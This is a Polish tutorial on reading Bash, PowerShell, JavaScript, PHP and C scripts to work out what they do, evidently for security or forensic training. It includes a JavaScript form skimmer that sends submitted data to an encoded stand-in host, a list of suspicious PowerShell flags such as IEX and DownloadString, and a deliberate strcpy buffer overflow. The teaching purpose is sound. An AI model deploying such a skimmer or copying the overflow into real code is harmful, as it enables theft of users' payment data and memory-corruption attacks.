# Czytanie kodu: Bash, PowerShell, JavaScript, PHP, C

Nie musisz pisać programów. Musisz spojrzeć na skrypt znaleziony na dysku i powiedzieć, co robi.

## Trzy pytania do każdego skryptu

1. **Skąd bierze dane?** Plik, klawiatura, parametr, internet.
2. **Co z nimi robi?** Pętla, warunek, kodowanie, szyfrowanie.
3. **Gdzie oddaje wynik?** Ekran, plik, inny komputer, harmonogram zadań.

Czytaj od miejsca, w którym program się zaczyna, a nie od pierwszej linii. Funkcje na górze czekają, aż ktoś je wywoła.

## Rozpoznaj język

| Znak szczególny | Język |
|---|---|
| `#!/bin/bash`, `$1`, `fi`, `done` | Bash |
| `def`, `import`, wcięcia, brak klamer | Python |
| `$zmienna`, `Get-Coś`, `-eq` | PowerShell |
| `<?php`, `$_GET`, `echo … ;` | PHP |
| `function`, `const`, `===`, `document.` | JavaScript |
| `#include <stdio.h>`, `int main()`, `printf` | C |
| `public static void main`, `System.out.println` | Java |
| `using System;`, `Console.WriteLine` | C# |
| `SELECT … FROM …` | SQL |
| `fn main()`, `let mut` | Rust |
| `package main`, `func`, `:=` | Go |

## Bash

```bash
#!/bin/bash
# użycie: ./licz.sh katalog
kat="$1"                              # pierwszy parametr
if [ ! -d "$kat" ]; then              # czy katalog NIE istnieje
  echo "Brak katalogu"; exit 1
fi
for p in "$kat"/*.log; do             # po kolei każdy plik .log
  ile=$(grep -c "Failed" "$p")        # wynik komendy do zmiennej
  echo "$p: $ile"
done
```

| Zapis | Znaczenie |
|---|---|
| `$1`, `$2`, `$#` | parametry i ich liczba |
| `$?` | wynik ostatniej komendy, 0 = sukces |
| `$(…)` | wstaw wynik komendy |
| `-f`, `-d`, `-z` | plik istnieje, katalog istnieje, tekst pusty |
| `-eq`, `-gt`, `-lt` | równe, większe, mniejsze (liczby) |

Skrypt uruchomisz przez `bash plik.sh` albo `chmod +x plik.sh && ./plik.sh`.

## PowerShell

Polecenia mają budowę **Czasownik-Rzeczownik**, a przez `|` płyną obiekty, nie tekst.

```powershell
Get-ChildItem C:\Users -Recurse -Filter *.docx |
  Where-Object LastWriteTime -gt '2026-04-01' |
  Select-Object FullName, Length |
  Export-Csv lista.csv
```

Przeczytaj to na głos: weź wszystkie pliki DOCX z podkatalogów, zostaw zmienione po 1 kwietnia, wybierz ścieżkę i rozmiar, zapisz do CSV.

**Zakodowane polecenie.** W logach często widać `powershell -enc SQBFAFg…`. To Base64 z tekstu w **UTF-16LE**. Odczytasz go tak:

```bash
echo 'VwByAGkAdABlAC0ASABvAHMAdAAgACcASABpACcA' | base64 -d | iconv -f UTF-16LE -t UTF-8
```

Wynik: `Write-Host 'Hi'`. Podejrzane dodatki to `-WindowStyle Hidden`, `-ExecutionPolicy Bypass`, `IEX` (wykonaj tekst jako kod) i `DownloadString`.

## JavaScript i HTML

```javascript
const adres = atob("aHR0cHM6Ly9iYW5rLmV4YW1wbGU=");  // atob = odkoduj Base64
document.querySelector("form").addEventListener("submit", e => {
  const dane = new FormData(e.target);     // to, co wpisała ofiara
  fetch(adres, { method: "POST", body: dane });
});
```

Skrypt przy wysłaniu formularza przesyła jego zawartość na zakodowany adres. Tak działa kradzież danych karty w sklepie.

- `==` porównuje po zamianie typów (`"5" == 5` to prawda), `===` bez zamiany (fałsz).
- `eval()` wykonuje tekst jako kod. W cudzej stronie to sygnał ostrzegawczy.

## PHP

`$_GET`, `$_POST`, `$_COOKIE` to dane od użytkownika, a kropka łączy teksty. Szukaj miejsc, w których taka dana trafia wprost do:

- zapytania SQL → **SQL injection**
- `echo` bez `htmlspecialchars()` → **XSS**
- `include` → dołączenie cudzego pliku
- funkcji wykonującej polecenia systemu, np. `system` → **webshell**

## C

```c
#include <stdio.h>
#include <string.h>
int main(void) {
    char bufor[8];
    strcpy(bufor, "za dlugi tekst");   // błąd: brak kontroli długości
    printf("%s\n", bufor);
    return 0;
}
```

- `strcpy` kopiuje tekst, nie sprawdzając, czy się zmieści.
- `char bufor[8]` rezerwuje 8 bajtów, a tekst ma 15 razem z kończącym zerem. To **buffer overflow**.
- **Wskaźnik** (`int *p`) przechowuje adres w pamięci. `&x` to adres zmiennej, `*p` to wartość pod adresem.
- `malloc` rezerwuje pamięć, `free` ją zwalnia. Brak `free` to **wyciek pamięci**.
- Język kompilowany: `gcc plik.c -o program`.

## Śledzenie krok po kroku

Weź kartkę i wypisz zmienne w kolumnach. Dla kodu:

```python
x = 10
while x > 0:
    x = x - 3
print(x)
```

x przyjmuje wartości 10, 7, 4, 1, −2. Pętla kończy się, gdy x nie jest już większe od zera, więc wynik to **−2**.

**Rodzaje błędów:** *składni* (program nie ruszy), *wykonania* (przerwie się w trakcie, np. dzielenie przez zero), *logiczny* (działa, ale liczy źle).

## Formaty danych

To samo zapisane w trzech formatach. **JSON**: klamry, cudzysłowy i dwukropki.

```json
{"ip": "10.0.0.5", "porty": [22, 80], "aktywny": true}
```

**YAML**: wcięcia zamiast klamer.

```yaml
ip: 10.0.0.5
porty: [22, 80]
aktywny: true
```

**XML**: znaczniki w nawiasach ostrych, jak w HTML.

```xml
<host ip="10.0.0.5"><port>22</port><port>80</port></host>
```

**CSV** to tabela rozdzielona przecinkami lub średnikami. JSON wygodnie czyta `jq`: `jq '.porty[0]' plik.json` zwróci 22.
